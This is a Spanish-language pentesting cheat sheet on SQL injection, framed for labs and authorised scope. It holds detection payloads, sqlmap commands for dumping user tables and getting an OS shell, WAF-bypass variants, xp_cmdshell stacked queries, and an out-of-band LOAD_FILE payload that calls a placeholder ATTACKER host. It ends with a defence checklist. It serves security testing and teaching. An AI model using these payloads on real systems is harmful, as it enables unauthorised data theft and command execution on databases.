---
tags: [pentest, web, sqli, sqlmap, owasp]
---

# SQL Injection (SQLi)

Inyección de SQL en parámetros, cabeceras o cookies cuando la entrada se concatena a una consulta. Solo en **labs, DVWA/Juice Shop, CTF o scope autorizado**.

## Detección rápida

| Payload / comando | Para qué sirve |
|---|---|
| `'`, `"`, `\`, `;--`, `' OR '1'='1` | Provocar error de sintaxis o alterar la condición: si cambia la respuesta, hay candidato |
| `' AND 1=1--` vs `' AND 1=2--` | Compara respuestas para confirmar inyección booleana ciega |
| `' UNION SELECT 1,2,3--` | Determinar número de columnas y exfiltrar en la misma consulta |
| `ORDER BY 1..N--` | Contar columnas por error al superar el número real |
| `curl -i 'http://TARGET/item?id=1%27%20AND%201=1--'` | Probar manualmente con URL-encoding para no romper el shell |
| `sqlmap -u 'http://TARGET/item?id=1' --batch --level=3 --risk=2` | Automatiza detección y explotación (lab/autorizado) |
| `sqlmap -u URL -r request.txt -p id --dbs` | Usa una petición guardada de Burp (`-r`) y lista bases de datos |
| `sqlmap -u URL --technique=B --time-sec=5` | Fuerza técnica *time-based blind* con retardo de 5 s |
| `sqlmap -u URL --os-shell` | Intenta obtener shell del SO (requiere permisos del DB user, p. ej. `FILE`/`xp_cmdshell`) |
| `sqlmap -u URL --dump -D DB -T users` | Vuelca una tabla (evidencia sensible → `REDACTED`) |
| `sqlmap -u URL --proxy=http://127.0.0.1:8080` | Enruta por Burp para inspeccionar tráfico |

## Tipos y cuándo usar cada uno

| Tipo | Señal | Técnica |
|---|---|---|
| **In-band (error / UNION)** | El error SQL o los resultados se muestran en la respuesta | `UNION SELECT`, `extractvalue()`, `updatexml()` |
| **Boolean blind** | No hay errores ni datos, pero la respuesta cambia | `AND 1=1` vs `AND 1=2`, `SUBSTRING(...)='a'` |
| **Time blind** | Respuesta idéntica, pero retrasable | `SLEEP(5)` / `BENCHMARK()` / `WAITFOR DELAY '0:0:5'` |
| **Out-of-band (OOB)** | Sin diferencia observable, pero la DB hace DNS/HTTP saliente | `LOAD_FILE('\\\\ATTACKER\\x')`, `UTL_HTTP` (Oracle) |
| **Stacked queries** | El motor permite `;` y múltiples sentencias | `; INSERT ...`, `; EXEC xp_cmdshell ...` (MSSQL) |

## MOTS por motor

| Motor | Funciones útiles |
|---|---|
| MySQL / MariaDB | `VERSION()`, `DATABASE()`, `user()`, `@@datadir`, `LOAD_FILE()`, `INTO OUTFILE` |
| PostgreSQL | `version()`, `current_user`, `pg_sleep(5)`, `COPY ... TO PROGRAM` (superuser) |
| MSSQL | `@@VERSION`, `db_name()`, `WAITFOR DELAY`, `xp_cmdshell` |
| Oracle | `user`, `SYS_CONTEXT('USERENV','DB_NAME')`, `UTL_HTTP` |
| SQLite | `sqlite_version()`, `GROUP_CONCAT()`, sin `SLEEP` (usa `randomblob()` pesado) |

## WAF / filtros básicos (lab)

```text
' OR 1=1--            → prueba base
' oR 1=1--            → mayúsculas mezcladas
' OR/**/1=1--         → comentarios en vez de espacios
' OR 1=1 LIMIT 1      → sin comentario final
%27%20OR%201%3D1--    → URL-encoding doble
```
> Un WAF real no se «salta» con una sola cadena: analiza qué filtra y qué llega al backend (errores, timing, parámetros alternativos, JSON, cabeceras).

## Defensa

```text
1. Consultas parametrizadas / prepared statements (ORM bien usado), NUNCA concatenación
2. Menor privilegio del usuario de DB (sin FILE, sin SUPER, sin xp_cmdshell)
3. Validación y whitelist de tipos (id = entero)
4. WAF como capa adicional, nunca como única defensa
5. Logs y alertas de errores SQL y patrones UNION/SLEEP
```

Ver [[03-WEB/API Testing|API Testing]], [[25-SERVICIOS-VULNERABLES/04 - Bases de Datos y Cache|Bases de Datos]] y [[22-DEVELOPMENT/24 - AppSec Practico para Devs|AppSec]].
